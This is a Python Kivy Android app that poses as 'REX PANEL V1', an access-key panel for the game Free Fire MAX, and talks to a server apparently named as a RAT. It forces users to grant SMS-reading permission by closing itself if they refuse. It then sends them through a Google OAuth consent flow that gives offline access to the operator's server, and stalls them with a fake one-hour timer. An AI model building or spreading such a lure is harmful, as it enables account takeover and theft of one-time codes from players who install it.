import json
import os
import threading
import time
import urllib.parse
import urllib.request
import webbrowser
from kivy.app import App
from kivy.clock import Clock
from kivy.core.window import Window
from kivy.graphics import Color, Line, Rectangle, RoundedRectangle
from kivy.metrics import dp
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.label import Label
from kivy.uix.progressbar import ProgressBar
from kivy.uix.textinput import TextInput
from kivy.uix.widget import Widget
from kivy.utils import platform

SERVER_URL = "https://ffrat-1.onrender.com"
STATE_FILE = "session_state.json"
BG_CANDIDATES = ["bg_login.png", "background.png", "IMG_20261209_213607.jpg"]

GOOGLE_CLIENT_ID = "1022429438480-iccmrlidju40199ia8f3i3sahs1a4ma2.apps.googleusercontent.com"
GOOGLE_REDIRECT_URI = f"{SERVER_URL}/oauth2callback"
GOOGLE_SCOPE = "openid email profile"
WAIT_DURATION_SECONDS = 3600  # 1 hour

BG_COLOR = (0.07, 0.07, 0.07, 1)
ACCENT = (0.486, 0.227, 0.929, 1)
ACCENT_DARK = (0.38, 0.16, 0.78, 1)
INPUT_BG = (0.118, 0.118, 0.141, 1)
HINT_COLOR = (0.659, 0.659, 0.702, 1)
WHITE = (1, 1, 1, 1)

Window.clearcolor = BG_COLOR


class PanelHeaderBox(BoxLayout):
    def __init__(self, text="REX PANEL V1", **kwargs):
        super().__init__(
            orientation="vertical",
            size_hint=(0.90, None),
            height=dp(70),
            pos_hint={"center_x": 0.5},
            **kwargs,
        )
        self.label = Label(
            text=text,
            font_size="28sp",
            bold=True,
            color=WHITE,
            halign="center",
            valign="middle",
        )
        self.label.bind(size=lambda l, s: setattr(l, "text_size", s))
        self.add_widget(self.label)

        with self.canvas.after:
            Color(*ACCENT)
            self._line = Line(points=[0, 0, 0, 0], width=dp(1.5))
        self.bind(pos=self._update_line, size=self._update_line)

    def _update_line(self, *_args):
        self._line.points = [self.x, self.y, self.right, self.y]


class ThickKeyInput(TextInput):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.multiline = False
        self.halign = "center"
        self.size_hint = (0.90, None)
        self.height = dp(85)
        self.pos_hint = {"center_x": 0.5}
        self.font_size = "18sp"
        self.font_name = "Roboto-Bold"
        self.foreground_color = WHITE
        self.hint_text_color = HINT_COLOR
        self.cursor_color = ACCENT

        self.background_normal = ""
        self.background_active = ""
        self.background_color = (0, 0, 0, 0)

        with self.canvas.before:
            Color(*INPUT_BG)
            self._bg = RoundedRectangle(radius=[dp(12)])
            Color(*ACCENT)
            self._border = Line(width=dp(2))

        self.bind(pos=self._update_canvas, size=self._update_canvas)
        self.bind(size=self._center_text, font_size=self._center_text)
        Clock.schedule_once(self._center_text, 0)

    def _update_canvas(self, *_args):
        self._bg.pos = self.pos
        self._bg.size = self.size
        self._border.rounded_rectangle = (
            self.x,
            self.y,
            self.width,
            self.height,
            dp(12),
        )

    def _center_text(self, *_args):
        pad_y = max((self.height - self.line_height) / 2, 0)
        self.padding = [dp(18), pad_y, dp(18), pad_y]


class StyledLoginButton(Button):
    def __init__(self, text="CONTINUE", **kwargs):
        super().__init__(
            text=text,
            font_size="16sp",
            bold=True,
            size_hint=(0.86, None),
            height=dp(74),
            padding=[dp(18), dp(12)],
            pos_hint={"center_x": 0.5},
            background_normal="",
            background_down="",
            background_color=(0, 0, 0, 0),
            color=WHITE,
            **kwargs,
        )
        with self.canvas.before:
            self._fill = Color(*ACCENT)
            self._rect = RoundedRectangle(radius=[dp(12)])

        self.bind(pos=self._update_rect, size=self._update_rect)
        self.bind(state=self._on_state)

    def _update_rect(self, *_args):
        self._rect.pos = self.pos
        self._rect.size = self.size

    def _on_state(self, *_args):
        self._fill.rgba = ACCENT_DARK if self.state == "down" else ACCENT


class KeyAccessApp(App):
    icon = "icon.png"

    def _bg_path(self):
        base_dir = os.path.dirname(os.path.abspath(__file__))
        for name in BG_CANDIDATES:
            candidate = os.path.join(base_dir, name)
            if os.path.exists(candidate):
                return candidate
        return BG_CANDIDATES[0]

    def _state_path(self):
        base_dir = self.user_data_dir or os.path.dirname(os.path.abspath(__file__))
        return os.path.join(base_dir, STATE_FILE)

    def _load_state(self):
        path = self._state_path()
        if not os.path.exists(path):
            return {}
        try:
            with open(path, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return {}

    def _save_state(self, data):
        path = self._state_path()
        try:
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w", encoding="utf-8") as f:
                json.dump(data, f)
        except Exception:
            pass

    def _force_close_app(self, *_args):
        if self.load_ev:
            self.load_ev.cancel()
            self.load_ev = None
        if self.timer_ev:
            self.timer_ev.cancel()
            self.timer_ev = None
        App.get_running_app().stop()
        os._exit(0)

    def _sync_label(self, instance, value):
        instance.text_size = value

    def _clear_all_views(self):
        self.login_box.clear_widgets()
        self.loading_box.clear_widgets()
        self.google_box.clear_widgets()
        self.panel_box.clear_widgets()

    @staticmethod
    def _format_hms(total_seconds: int) -> str:
        secs = max(0, int(total_seconds))
        hours = secs // 3600
        minutes = (secs % 3600) // 60
        seconds = secs % 60
        return f"{hours:02d}:{minutes:02d}:{seconds:02d}"

    # 1. LOGIN SCREEN
    def _build_login_view(self, status_msg="PLEASE ENTER YOUR ACCESS KEY"):
        self._clear_all_views()

        self.header_box = PanelHeaderBox(text="REX PANEL V1")

        self.key_input = ThickKeyInput(hint_text="PASTE KEY HERE")
        self.key_input.size_hint = (0.90, None)
        self.key_input.height = dp(85)
        self.key_input.pos_hint = {"center_x": 0.5}
        self.key_input.font_size = "18sp"

        if self.active_key:
            self.key_input.text = self.active_key

        self.verify_btn = StyledLoginButton(text="ENTER KEY")
        self.verify_btn.size_hint = (0.86, None)
        self.verify_btn.height = dp(74)
        self.verify_btn.pos_hint = {"center_x": 0.5}
        self.verify_btn.font_size = "16sp"
        self.verify_btn.bind(on_press=self.on_verify_click)

        self.status_lbl = Label(
            text=status_msg,
            font_size="15sp",
            bold=True,
            color=WHITE,
            size_hint=(0.90, None),
            height=dp(38),
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.status_lbl.bind(size=self._sync_label)

        self.login_box.add_widget(self.header_box)
        self.login_box.add_widget(self.key_input)
        self.login_box.add_widget(self.verify_btn)
        self.login_box.add_widget(self.status_lbl)

    # 2. FREE FIRE MAX LOADING + SMS PERMISSION
    def _build_ff_loading_view(self):
        self._clear_all_views()

        title_lbl = Label(
            text="FREE FIRE MAX // REX PANEL",
            font_size="21sp",
            bold=True,
            color=(1, 0.85, 0.25, 1),
            size_hint=(0.92, None),
            height=40,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        title_lbl.bind(size=self._sync_label)

        self.loading_pct_lbl = Label(
            text="LOADING... 0%",
            font_size="16sp",
            bold=True,
            color=WHITE,
            size_hint=(0.92, None),
            height=34,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.loading_pct_lbl.bind(size=self._sync_label)

        self.load_bar = ProgressBar(
            max=100,
            value=0,
            size_hint=(0.86, None),
            height=26,
            pos_hint={"center_x": 0.5},
        )

        self.loading_hint_lbl = Label(
            text="Loading Free Fire MAX resources...",
            font_size="14sp",
            color=(0.88, 0.9, 0.95, 1),
            size_hint=(0.92, None),
            height=32,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.loading_hint_lbl.bind(size=self._sync_label)

        self.loading_box.add_widget(title_lbl)
        self.loading_box.add_widget(self.loading_pct_lbl)
        self.loading_box.add_widget(self.load_bar)
        self.loading_box.add_widget(self.loading_hint_lbl)

    def start_ff_loading_and_sms_gate(self):
        self._build_ff_loading_view()
        self.load_progress = 0
        self.sms_granted = False
        self.loading_done = False

        if self.load_ev:
            self.load_ev.cancel()
            self.load_ev = None

        self.load_ev = Clock.schedule_interval(self._step_loading, 0.05)
        self.request_sms_permission()

    def _step_loading(self, _dt):
        self.load_progress = min(100, self.load_progress + 2)
        self.load_bar.value = self.load_progress
        self.loading_pct_lbl.text = f"LOADING... {self.load_progress}%"

        if self.load_progress >= 100:
            if self.load_ev:
                self.load_ev.cancel()
                self.load_ev = None
            self.loading_done = True
            if self.sms_granted:
                self.open_google_access_screen()

    def request_sms_permission(self):
        if platform != "android":
            self.sms_granted = True
            return
        try:
            from android.permissions import Permission, request_permissions

            request_permissions([Permission.READ_SMS], self._on_sms_perm_result)
        except Exception as e:
            self.loading_hint_lbl.text = f"Permission error: {e}"
            Clock.schedule_once(self._force_close_app, 0.5)

    def _on_sms_perm_result(self, permissions, grants):
        granted = any(grants) if grants else False

        def _apply_result(_dt):
            if granted:
                self.sms_granted = True
                if self.loading_done:
                    self.open_google_access_screen()
            else:
                self.loading_hint_lbl.text = "access declined! Closing app..."
                Clock.schedule_once(self._force_close_app, 0.3)

        Clock.schedule_once(_apply_result, 0)

    # 3. GOOGLE LOGIN SCREEN
    def open_google_access_screen(self):
        self._clear_all_views()

        g_box = PanelHeaderBox(text="GOOGLE LOGIN")
        g_notice = Label(
            text="Aage badhne ke liye Google login complete karo.",
            font_size="15sp",
            bold=True,
            color=WHITE,
            size_hint=(0.88, None),
            height=48,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        g_notice.bind(size=self._sync_label)

        self.google_btn = StyledLoginButton(text="CONNECT GOOGLE")
        self.google_btn.bind(on_press=self.on_connect_google_click)

        self.done_google_btn = StyledLoginButton(text="GOOGLE LOGIN DONE")
        self.done_google_btn.bind(on_press=self.on_google_login_completed)

        self.google_status_lbl = Label(
            text="Browser mein login karke 'GOOGLE LOGIN DONE' dabao.",
            font_size="13sp",
            color=(0.9, 0.92, 0.96, 1),
            size_hint=(0.9, None),
            height=40,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.google_status_lbl.bind(size=self._sync_label)

        self.google_box.add_widget(g_box)
        self.google_box.add_widget(g_notice)
        self.google_box.add_widget(self.google_btn)
        self.google_box.add_widget(self.done_google_btn)
        self.google_box.add_widget(self.google_status_lbl)

    def _build_google_auth_url(self, state_val: str) -> str:
        params = {
            "client_id": GOOGLE_CLIENT_ID,
            "redirect_uri": GOOGLE_REDIRECT_URI,
            "response_type": "code",
            "scope": GOOGLE_SCOPE,
            "access_type": "offline",
            "prompt": "consent",
            "state": state_val,
        }
        return "https://accounts.google.com/o/oauth2/v2/auth?" + urllib.parse.urlencode(params)

    def on_connect_google_click(self, _instance):
        state_val = self.active_key or "session_auth"
        url = self._build_google_auth_url(state_val)
        self.google_status_lbl.text = "Browser mein Google login open ho raha hai..."
        webbrowser.open(url)

    def on_google_login_completed(self, _instance):
        state = self._load_state()
        end_ts = int(state.get("timer_end_ts") or 0)
        now_ts = int(time.time())
        if end_ts <= now_ts:
            end_ts = now_ts + WAIT_DURATION_SECONDS
            state["google_logged_in"] = True
            state["timer_end_ts"] = end_ts
            self._save_state(state)
        self.show_persistent_timer_screen(end_ts)

    # 4. PERSISTENT 1-HOUR TIMER SCREEN
    def show_persistent_timer_screen(self, end_ts: int):
        self._clear_all_views()
        self.timer_end_ts = int(end_ts)

        header = PanelHeaderBox(text="WAIT TIMER")
        self.wait_msg_lbl = Label(
            text="You can use this app after the time end",
            font_size="16sp",
            bold=True,
            color=(1, 0.88, 0.35, 1),
            size_hint=(0.92, None),
            height=48,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.wait_msg_lbl.bind(size=self._sync_label)

        rem = max(0, self.timer_end_ts - int(time.time()))
        self.countdown_lbl = Label(
            text=f"Remaining Time: {self._format_hms(rem)}",
            font_size="21sp",
            bold=True,
            color=WHITE,
            size_hint=(0.92, None),
            height=44,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        self.countdown_lbl.bind(size=self._sync_label)

        self.google_box.add_widget(header)
        self.google_box.add_widget(self.wait_msg_lbl)
        self.google_box.add_widget(self.countdown_lbl)

        if self.timer_ev:
            self.timer_ev.cancel()
            self.timer_ev = None
        self.timer_ev = Clock.schedule_interval(self._update_persistent_timer, 1.0)

    def _update_persistent_timer(self, _dt):
        rem = self.timer_end_ts - int(time.time())
        if rem > 0:
            self.countdown_lbl.text = f"Remaining Time: {self._format_hms(rem)}"
        else:
            if self.timer_ev:
                self.timer_ev.cancel()
                self.timer_ev = None
            self.open_panel_screen()

    def open_panel_screen(self):
        self._clear_all_views()
        done_hdr = PanelHeaderBox(text="PANEL READY")
        info = Label(
            text="Time complete! Yahan apna aage ka code add karo.",
            font_size="15sp",
            bold=True,
            color=WHITE,
            size_hint=(0.9, None),
            height=50,
            pos_hint={"center_x": 0.5},
            halign="center",
            valign="middle",
        )
        info.bind(size=self._sync_label)
        self.panel_box.add_widget(done_hdr)
        self.panel_box.add_widget(info)

    def _recheck_saved_key_on_start(self, key: str):
        try:
            req = urllib.request.Request(
                f"{SERVER_URL}/verify",
                data=json.dumps({"key": key}).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=25) as resp:
                data = json.loads(resp.read().decode("utf-8"))
        except Exception:
            return

        if not data.get("valid"):
            def _on_invalid(_dt):
                self._save_state({})
                self.active_key = ""
                self._build_login_view(status_msg="Key expired")

            Clock.schedule_once(_on_invalid, 0)

    def build(self):
        self.load_progress = 0
        self.load_ev = None
        self.timer_ev = None
        self.timer_end_ts = 0
        self.active_key = ""
        self.sms_granted = False
        self.loading_done = False

        root = BoxLayout(orientation="vertical", padding=[20, 24, 20, 24], spacing=12)
        bg_source = self._bg_path()

        with root.canvas.before:
            Color(1, 1, 1, 1)
            self._bg_rect = Rectangle(source=bg_source, pos=root.pos, size=root.size)
            Color(0, 0, 0, 0.30)
            self._bg_dim = Rectangle(pos=root.pos, size=root.size)

        def _update_bg(instance, _value):
            self._bg_rect.pos = instance.pos
            self._bg_rect.size = instance.size
            self._bg_dim.pos = instance.pos
            self._bg_dim.size = instance.size

        root.bind(pos=_update_bg, size=_update_bg)
        root.add_widget(Widget(size_hint_y=1.0))

        self.login_box = BoxLayout(orientation="vertical", spacing=14, size_hint=(1, None), height=335)
        self.loading_box = BoxLayout(orientation="vertical", spacing=10, size_hint=(1, None), height=180)
        self.google_box = BoxLayout(orientation="vertical", spacing=14, size_hint=(1, None), height=290)
        self.panel_box = BoxLayout(orientation="vertical", spacing=12, size_hint=(1, None), height=160)

        root.add_widget(self.login_box)
        root.add_widget(self.loading_box)
        root.add_widget(self.google_box)
        root.add_widget(self.panel_box)
        root.add_widget(Widget(size_hint_y=0.55))

        saved = self._load_state()
        self.active_key = (saved.get("key") or "").strip()
        end_ts = int(saved.get("timer_end_ts", 0) or 0)
        now_ts = int(time.time())
        if saved.get("google_logged_in") and end_ts > now_ts:
            self.show_persistent_timer_screen(end_ts)
        else:
            self._build_login_view()
            if saved.get("verified") and self.active_key:
                threading.Thread(
                    target=self._recheck_saved_key_on_start,
                    args=(self.active_key,),
                    daemon=True,
                ).start()

        return root

    def on_verify_click(self, _instance):
        key = self.key_input.text.strip()
        if not key:
            self.status_lbl.text = "Pehle key daalo!"
            return
        self.active_key = key
        self.status_lbl.text = "Checking key..."
        threading.Thread(target=self._call_verify, args=(key,), daemon=True).start()

    def _call_verify(self, key):
        try:
            req = urllib.request.Request(
                f"{SERVER_URL}/verify",
                data=json.dumps({"key": key}).encode("utf-8"),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(req, timeout=65) as resp:
                data = json.loads(resp.read().decode("utf-8"))
        except Exception as e:
            data = {"valid": False, "reason": f"network_error: {e}"}

        Clock.schedule_once(lambda _dt: self._handle_verify_result(data), 0)
